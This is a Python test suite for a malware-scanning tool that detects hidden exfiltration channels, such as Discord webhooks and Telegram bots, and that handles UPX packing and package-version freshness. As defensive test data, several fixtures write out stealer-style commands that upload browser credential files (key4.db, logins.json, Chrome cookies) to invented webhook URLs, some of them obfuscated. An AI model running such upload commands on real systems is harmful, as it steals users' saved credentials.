"""Where what is stolen would go. Every address here is invented, and none is ever contacted."""

import base64
import hashlib
import json
import time
import zlib
from datetime import UTC, datetime, timedelta

import pytest

from route import exits, files, kinds, locks, projects, registries, report, traces
from route.case import PROOF, Case
from route.tools import Tool
from whatwillrun.reputation import BAZAAR, MalwareBazaar

HOOK = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
BOT = "https://api.telegram.org/bot1234567890:AAabcdefghijklmnopqrstuvwxyzABCDEFG/sendDocument"
COOKIES = r"C:\Users\x\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies"


def coded(text):
    return base64.b64encode(text.encode()).decode()


@pytest.mark.parametrize(("line", "kind", "hidden"), [
    (HOOK, "discord", ""), (BOT, "telegram", ""), (f"x = b64decode('{coded(HOOK)}')", "discord", "base64"), (f"'{coded(coded(BOT))}'", "telegram", "base64"),
    (HOOK.encode().hex(), "discord", "hex"), (HOOK[::-1], "discord", "backwards"),
    (base64.b64encode(HOOK.encode("utf-16-le")).decode(), "discord", "base64"), (base64.b64encode(zlib.compress(HOOK.encode() * 3)).decode(), "discord", "base64"),
    ("token = '1234567890:AAabcdefghijklmnopqrstuvwxyzABCDEFG'", "telegram", ""),
])  # fmt: skip
def test_a_way_out_is_found_even_when_it_is_hidden(line, kind, hidden):
    found = exits.find(["import os", line])
    assert (found[0].kind, found[0].hidden) == (kind, hidden)
    assert all(
        "AbCdEf" not in one.where and "AAabc" not in one.where for one in found
    )  # its secret part is not told


@pytest.mark.parametrize("line", [
    "see https://discord.com/channels/1/2 and https://discord.gg/abc", "https://telegram.org/faq", "version 1.2.3.4", "http://127.0.0.1:8080/", "http://192.168.1.20/a",
    "smtp.gmail.com", "https://steamcommunity.com/profiles/76561197960287930", "http://93.184.216.34/file", "A" * 5_000, coded("just a sentence that is long enough to be read"),
])  # fmt: skip
def test_an_ordinary_address_is_no_way_out(line):
    assert exits.find([line]) == []


def test_some_places_only_count_beside_secrets():
    lines = [
        "smtp.gmail.com",
        "https://steamcommunity.com/profiles/76561197960287930",
        "http://93.184.216.34:13441/",
    ]
    assert [one.kind for one in exits.find(lines, secrets=True)] == ["relay", "mail", "server"]


def test_the_secret_part_never_reaches_the_report():
    for line in (HOOK, BOT):
        shown = traces.look([line])[0].text
        assert "AbCdEf" not in shown and "AAabc" not in shown and "…" in shown
    assert traces.mask("nothing here 12:30") == "nothing here 12:30"


def route(tmp_path, monkeypatch, name, text):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path / "home"))
    for variable in ("VT_API_KEY", "VIRUSTOTAL_API_KEY", "ABUSECH_AUTH_KEY"):
        monkeypatch.setenv(variable, "")
    case = Case.open(name, "file", name, "en")
    path = tmp_path / name
    path.write_text(text, "utf-8")
    made = files.FileRoute(case)
    made.items = [files.unpack.describe(1, path, name)]
    made._plan_traces()
    made._do(case.step("traces"), made._traces)
    made._do(case.step("exits"), made._exits)
    return made, case


def test_secrets_and_a_hidden_channel_are_a_stealer(tmp_path, monkeypatch):
    _made, case = route(
        tmp_path, monkeypatch, "a.py", f"p = r'{COOKIES}'\nk = 'key4.db'\nsend(b64decode('{coded(HOOK)}'))\n"
    )
    assert "Discord" in case.step("exits").result and "base64" in case.step("exits").result
    assert any(one.weight == PROOF and one.family == "secrets" for one in case.findings)
    assert any("Discord channel" in one["text"] for one in case.happens)


def test_nothing_is_said_of_an_ordinary_script(tmp_path, monkeypatch):
    _, case = route(tmp_path, monkeypatch, "a.py", "print('hello')\n")
    assert case.step("exits").result.startswith("no channel") and not case.findings


def test_what_a_known_malware_takes_is_told(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "print('hello')\n")
    case.find(PROOF, "yara", "SIGNATURE_BASE_Lumma_Stealer: detects it")
    made._known_malware()
    row = case.happens[-1]
    assert (
        "Lumma Stealer" in row["text"]
        and "passwords saved in the browsers" in row["text"]
        and "attack.mitre.org" in row["how"]
    )


def test_the_servers_that_a_sandbox_read_in_the_malware():
    from web import FakeWeb

    told = {"query_status": "ok", "data": [{"sha256_hash": "a" * 64, "signature": "RedLineStealer", "vendor_intel": {
        "Triage": {"malware_config": [{"extraction": "c2", "family": "redline", "c2": "93.184.216.34:13441"}, "odd"]}}}]}  # fmt: skip
    assert MalwareBazaar(FakeWeb({f"{BAZAAR}?query=get_info&hash={'a' * 64}": told}), "k").look_up(
        "a" * 64
    ).servers == (("93.184.216.34:13441", "redline"),)
    told["data"][0]["vendor_intel"] = {"Triage": {"malware_config": None}}
    assert (
        MalwareBazaar(FakeWeb({f"{BAZAAR}?query=get_info&hash={'a' * 64}": told}), "k")
        .look_up("a" * 64)
        .servers
        == ()
    )


def test_threatfox_names_the_server(site):
    row = {
        "id": "1",
        "ioc": "93.184.216.34:13441",
        "threat_type": "botnet_cc",
        "malware_printable": "RedLine Stealer",
        "confidence_level": 100,
    }
    server = site({"/api/v1/": json.dumps({"query_status": "ok", "data": [row, {"threat_type": "other"}]})})
    found = exits.threatfox("k", "a" * 64, (), server.url.rstrip("/") + "/api/v1/")
    assert [(one.where, one.malware) for one in found] == [("93.184.216.34:13441", "RedLine Stealer")]
    assert exits.threatfox("k", "a" * 64, (), "http://127.0.0.1:9/") is None


# UPX: its own program undoes it


def test_the_mark_of_upx():
    assert locks.squeezed(b"MZ" + bytes(500) + b"UPX0") and locks.squeezed(b"\x7fELF", b"UPX!" + bytes(30))
    assert not locks.squeezed(b"MZ" + bytes(6_000) + b"UPX!")


@pytest.mark.parametrize(
    ("code", "written", "answer"), [(0, b"MZ the program", "UPX"), (1, None, "changed"), (2, b"MZ", "UPX")]
)
def test_what_upx_answers(tmp_path, monkeypatch, code, written, answer):
    asked = []

    def run(command, seconds, **more):
        asked.append(command)
        if written:
            (tmp_path / "out").write_bytes(written)
        return type("Ran", (), {"code": code, "late": False, "err": b"", "out": b""})()

    monkeypatch.setattr(locks, "run", run)
    told = locks.upx("C:/upx.exe", tmp_path / "-odd.exe", tmp_path / "out", 1_000)
    assert (told if isinstance(told, str) else told.by) == answer
    assert asked[0][-2] == "--" and "-d" in asked[0] and not (tmp_path / "out").exists()
    if written:
        assert told.whole and told.data == written


def test_a_program_that_upx_refuses_is_said(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "x")
    monkeypatch.setattr(Tool, "path", lambda self: tmp_path / "upx.exe")
    monkeypatch.setattr(locks, "upx", lambda *told: "changed")
    opened, why = made._unsqueeze(made.items[0], tmp_path / "f")
    assert (
        opened is None
        and "changed" in why
        and any("can no longer open it" in one.text for one in case.findings)
    )


# A version that has just come out


def days_ago(count):
    return (datetime.now(UTC) - timedelta(days=count)).strftime("%Y-%m-%dT%H:%M:%SZ")


def test_the_last_version_that_people_had_time_to_examine():
    dates = {
        "1.0.0": days_ago(400),
        "1.1.0": days_ago(30),
        "2.0.0-beta.1": days_ago(20),
        "1.2.0": days_ago(2),
    }
    assert registries.rested(dates, "1.2.0") == ("1.1.0", days_ago(30)[:10])
    assert registries.rested(dates, "1.1.0") == ("", "")
    assert registries.rested({"1.2.0": days_ago(2)}, "1.2.0") == ("", "")
    assert registries.rested({}, "1.2.0") == ("", "")


@pytest.mark.parametrize(("age", "rested", "holes", "words"), [
    (2, ("1.1.0", "2026-01-02"), 0, "or take version 1.1.0"), (2, ("1.1.0", "2026-01-02"), 3, "3 known holes"), (2, ("", ""), 0, "wait until"), (30, ("", ""), 0, "out for 30 days"),
])  # fmt: skip
def test_a_young_version_gives_an_advice_and_no_accusation(tmp_path, monkeypatch, age, rested, holes, words):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("thing", "package", "thing", "en")
    made = projects.ProjectRoute(case)
    made.got = registries.Got(
        name="thing", version="1.2.0", updated=days_ago(age)[:10], rested=rested, ecosystem="npm"
    )
    monkeypatch.setattr(registries, "post", lambda address, question: ({"vulns": [{}] * holes}, ""))
    step = case.plan("fresh", "origin", "?", "Its date")
    made._do(step, made._fresh)
    assert words in step.result and ("wait until" in step.result) == (age < 7)
    assert all(one.weight == "note" for one in case.findings) and len(case.findings) == (age < 7)


# What two hostile readings found


SECRETS = ("AAabcdefghijklmnopqrstuvwxyz", "AbCdEfGhIjKl", "yzABCDEFG", "0123456789")


@pytest.mark.parametrize(("name", "text"), [
    ("t.ps1", f"$p = \"$env:APPDATA\\key4.db\"\ncurl.exe -F document=@$p \"{BOT}\"\n"),
    ("w.ps1", f"Invoke-RestMethod -Uri '{HOOK}' -Method Post -InFile \"$env:APPDATA\\key4.db\"\n"),
    ("b.bat", f"@echo off\ncurl -F f=@key4.db {HOOK} & del key4.db\n"),
    ("c.py", f"import base64\nu = base64.b64decode('{coded(HOOK)}')\nopen('key4.db')\nopen('logins.json')\n"),
])  # fmt: skip
def test_no_file_of_the_check_holds_the_secret(tmp_path, monkeypatch, name, text):
    """The report is made to be shared: whoever has this address can read what was stolen."""
    monkeypatch.setattr(files.FileRoute, "_plan_claude", lambda self: [])
    made, case = route(tmp_path, monkeypatch, name, text)
    made._plan_reading()
    for id, work in (("script", made._scripts), ("traces", made._traces), ("exits", made._exits)):
        if case.step(id):
            made._do(case.step(id), work)
    made.close()
    case.save()
    (case.folder / "report.html").write_text(report.page(case), "utf-8")
    shown = {
        one.name: one.read_text("utf-8", "replace")
        for one in case.folder.rglob("*")
        if one.is_file() and "files" not in one.parts
    }
    assert "case.json" in shown and any("traces" in one for one in shown)
    clear = {name: [one for one in SECRETS if one in body] for name, body in shown.items()}
    assert not {name: found for name, found in clear.items() if found}


def test_what_is_shared_hides_a_secret_that_is_coded():
    assert exits.cover(f"x = '{coded(HOOK)}'") == "x = '…'" and "AbC" not in exits.cover(HOOK)
    ordinary = coded("a sentence that nobody has any reason to hide, at all")
    assert exits.cover(ordinary) == ordinary


@pytest.mark.parametrize("line", [
    f"{HOOK} ; key4.db", f"{BOT} ; logins.json", "key4.db" + " " * 100 + BOT, BOT.replace(":AA", "%3AAA"), HOOK.replace("/", "\\/"), HOOK[::-1] + " key4.db",
])  # fmt: skip
def test_a_line_is_masked_before_it_is_cut(line):
    shown = " ".join(one.text for one in traces.look([line]))
    assert not [one for one in ("AbCd", "UvWx", "AAabc", "qrstuv", "vutsrq", "xWvU") if one in shown]


def test_a_hostile_text_cannot_keep_it_busy():
    bomb = base64.b64encode(zlib.compress(b"A" * 2_000_000)).decode()
    nested = base64.b64encode(zlib.compress(" ".join([bomb] * 400).encode())).decode()
    budget, began = exits.Budget(seconds=2, room=20_000_000), time.perf_counter()
    exits.find([nested] * 200, budget=budget)
    assert budget.cut and time.perf_counter() - began < 8


def test_long_ordinary_words_do_not_hide_what_comes_after():
    assert exits.find(["C:/aaaaaaaaaaaaaaaaaaaaaaaaaa"] * 41_000 + [coded(HOOK)])[0].kind == "discord"


def test_threatfox_must_speak_of_this_very_address(site):
    row = {
        "id": "1",
        "ioc": "8.8.4.45:443",
        "threat_type": "botnet_cc",
        "malware_printable": "RedLine Stealer",
        "confidence_level": 100,
    }
    server = site({"/api/v1/": json.dumps({"query_status": "ok", "data": [row]})})
    found = exits.threatfox("k", "a" * 64, ["8.8.4.4"], server.url.rstrip("/") + "/api/v1/")
    assert [one.seen for one in found] == [False]  # the one of the fingerprint, and none for the address


def test_the_texts_of_floss_are_ways_out_too(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "print(1)")
    made.outs["a.py"] = [exits.Exit("discord", "1234…", "built")]
    made._do(case.step("exits"), made._exits)
    assert "built only while it runs" in case.step("exits").result
    made.outs = {}
    case.find("serious", "drops", "Can send to: Telegram bot")
    made._do(case.step("exits"), made._exits)
    assert "Telegram" in case.step("exits").result


def test_a_hidden_way_out_of_a_package_is_found_wherever_it_is(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("thing", "folder", "thing", "en")
    made = projects.ProjectRoute(case)
    made.items, made.texts = [], {"src/util.js": f"const k = atob('{coded(HOOK)}'); send(k)"}
    made._plan_traces()
    made._do(case.step("traces"), made._traces)
    assert "Discord" in case.step("exits").result and "Discord" in case.step("sends").result


def test_a_lock_behind_upx_is_still_a_lock(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "x")
    item = made.items[0]
    item.kind, item.notes["unlocked"] = "windows_program", "UPX"
    told = files.program.Program(
        packed=["random_code"], sections=[files.program.Section(".text", 9, 6.0, False)]
    )
    monkeypatch.setattr(made, "_program", lambda one, data=None: told)
    step = case.plan("abilities", "read", "?", "pefile")
    made._do(step, made._abilities)
    assert item.number in made.unread
    made.unread, item.notes["unlocked"] = set(), "VMProtect"
    made._do(step, made._abilities)
    assert not made.unread


def test_a_closed_program_of_linux_is_not_said_clean(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "x")
    made.items[0].kind = "linux_program"
    monkeypatch.setattr(locks, "squeezed", lambda *told: True)
    monkeypatch.setattr(made, "_unsqueeze", lambda item, folder: (None, "no"))
    made._unlock(made.items[0], b"\x7fELF", tmp_path)
    made.close()
    assert (
        any(gap.unread for gap in case.gaps)
        and case.step("traces").state == "unable"
        and case.verdict.answer == "check"
    )


@pytest.mark.parametrize(
    ("said", "answer"),
    [
        (b"NotPackedException: not packed by UPX", "other"),
        (b"CantUnpackException: file is possibly modified", "changed"),
    ],
)
def test_a_mark_of_upx_accuses_nobody(tmp_path, monkeypatch, said, answer):
    ran = type("Ran", (), {"code": 1, "late": False, "err": said, "out": b""})()
    monkeypatch.setattr(locks, "run", lambda *told, **more: ran)
    assert locks.upx("C:/upx.exe", tmp_path / "a", tmp_path / "out", 1_000) == answer


@pytest.mark.parametrize(("dates", "current", "answer"), [
    ({"5.2.0": 12, "3.9.9": 9, "5.3.0": 2}, "5.3.0", "5.2.0"), ({"5.0.0": 12, "4.17.21": 90, "4.17.22": 2}, "4.17.22", "4.17.21"), ({"5.0.0": 12, "4.17.22": 2}, "4.17.22", ""),
    ({"jq-1.7": 300, "jq-1.8": 2}, "jq-1.8", "jq-1.7"), ({"1.0.0+a": 90, "1.1.0+b": 1}, "1.1.0+b", "1.0.0+a"), ({"1.9.0": 90, "1.10.0": 80, "1.11.0": 1}, "1.11.0", "1.10.0"),
    ({"1.0.0": 5, "1.0.1": 1}, "1.0.1", ""), ({"nightly": 1, "1.0.0": 90}, "nightly", ""),
])  # fmt: skip
def test_the_version_that_is_advised_replaces_the_young_one(dates, current, answer):
    assert registries.rested({name: days_ago(age) for name, age in dates.items()}, current)[0] == answer


def test_a_version_that_npm_marks_as_bad_is_never_advised(tmp_path):
    from web import FakeWeb

    versions = {"1.0.0": {}, "1.1.0": {"deprecated": "compromised: steals tokens"}, "1.1.1": {"dist": {}}}
    told = {
        "versions": versions,
        "dist-tags": {"latest": "1.1.1"},
        "time": {"1.0.0": days_ago(200), "1.1.0": days_ago(90), "1.1.1": days_ago(2)},
    }
    assert (
        registries._npm(FakeWeb({"https://registry.npmjs.org/thing": told}), "thing", tmp_path).rested[0]
        == "1.0.0"
    )


def fresh(tmp_path, monkeypatch, ref="", pushed=0, releases=None, problem=""):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("o/r", "repository", "o/r", "en")
    made = projects.ProjectRoute(case)
    made.repository, made.ref = "o/r", ref
    monkeypatch.setattr(
        made, "_releases", lambda: {tag: days_ago(age) for tag, age in (releases or {}).items()}
    )
    monkeypatch.setattr(made.github, "_json", lambda path: ({"pushed_at": days_ago(pushed)}, ""))
    step = case.plan("fresh", "origin", "?", "Its date")
    made._do(step, made._fresh)
    return step


def test_the_date_is_the_one_of_what_was_read(tmp_path, monkeypatch):
    """A repository that was taken over an hour ago has an old release too."""
    step = fresh(tmp_path, monkeypatch, releases={"v1.0.0": 200})
    assert step.tone != "good" and "its last change is of" in step.result
    step = fresh(tmp_path, monkeypatch, pushed=200, releases={"v1.0.0": 200})
    assert step.tone == "good"
    step = fresh(tmp_path, monkeypatch, ref="v1.0.0", releases={"v1.0.0": 200, "v2.0.0": 1})
    assert "v1.0.0 is out for 200 days" in step.result and step.tone == "good"
    assert fresh(tmp_path, monkeypatch, ref="main", releases={"v1.0.0": 200}).state == "skipped"
    assert fresh(tmp_path, monkeypatch, releases={"v1.0.0": -3}).state == "skipped"


def test_no_version_is_advised_when_nobody_says_whether_it_has_holes(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("thing", "package", "thing", "en")
    made = projects.ProjectRoute(case)
    made.got = registries.Got(
        name="thing",
        version="1.2.0",
        updated=days_ago(1)[:10],
        rested=("1.1.0", "2026-01-02"),
        ecosystem="npm",
    )
    monkeypatch.setattr(registries, "post", lambda address, question: ({}, "timed out"))
    step = case.plan("fresh", "origin", "?", "Its date")
    made._do(step, made._fresh)
    assert "wait until" in step.result and "1.1.0" not in step.result


# Free services that many people use at the same time


@pytest.mark.parametrize(("answers", "answer"), [
    ({"cymru": True, "filescan": False}, "nothing_found"), ({"cymru": False, "filescan": True}, "nothing_found"), ({"cymru": False, "filescan": False}, "check"),
])  # fmt: skip
def test_the_silence_of_one_service_does_not_make_every_file_doubtful(tmp_path, monkeypatch, answers, answer):
    made, case = route(tmp_path, monkeypatch, "a.py", "print(1)")
    made.vouched[1] = "winget"
    for id, spoke in answers.items():
        step = case.plan(id, "known", "?", id)
        with case.working(step):
            if spoke:
                step.result = "no"
            else:
                case.fail(step, "no answer")
    made.close()
    assert case.verdict.answer == answer
    assert all(case.step(id).state == ("done" if spoke else "failed") for id, spoke in answers.items())


@pytest.mark.parametrize("line", [coded(HOOK), coded("x" + HOOK), coded("xy" + HOOK), coded(coded(BOT)), coded("z " + coded(BOT)), base64.b64encode(HOOK.encode("utf-16-le")).decode(),
                                  base64.b64encode(zlib.compress(HOOK.encode() * 3)).decode()])  # fmt: skip
def test_a_big_program_hides_it_no_better(line):
    found = exits.find(["ordinary text of a program"] * 100_000 + [line])
    assert found and found[0].kind in ("discord", "telegram")


# A text that is not one


def test_a_text_that_is_mostly_coded_was_not_read(tmp_path, monkeypatch):
    """A real one of the week: a piece of a trap, in a .txt. It holds no word that worries, and got NOTHING FOUND."""
    noise = "if ($a==$b){x++} n % {default:break} todo:[char] " * 1_500
    rows = ";".join(hashlib.sha512(str(number).encode()).hexdigest() * 5 for number in range(120))
    made, case = route(tmp_path, monkeypatch, "File2_exe_1.txt", noise + rows)
    made.vouched[1] = "somebody"
    made.close()
    assert any(gap.unread and "coded" in gap.text for gap in case.gaps) and case.verdict.answer == "check"


@pytest.mark.parametrize("text", [
    "An ordinary letter. " * 5_000, "a long row " + "Ab1" * 3_000, "<img src='data:image/png;base64," + "iVBORw0KGgo" * 3_000 + "'>",
    "\n".join(hashlib.sha256(str(number).encode()).hexdigest() for number in range(2_000)),  # a list of fingerprints
    "\n".join("M" * 64 for _ in range(2_000)),  # a certificate, or a file coded in short lines
])  # fmt: skip
def test_ordinary_texts_are_not_called_coded(text):
    assert not kinds.is_coded(text)
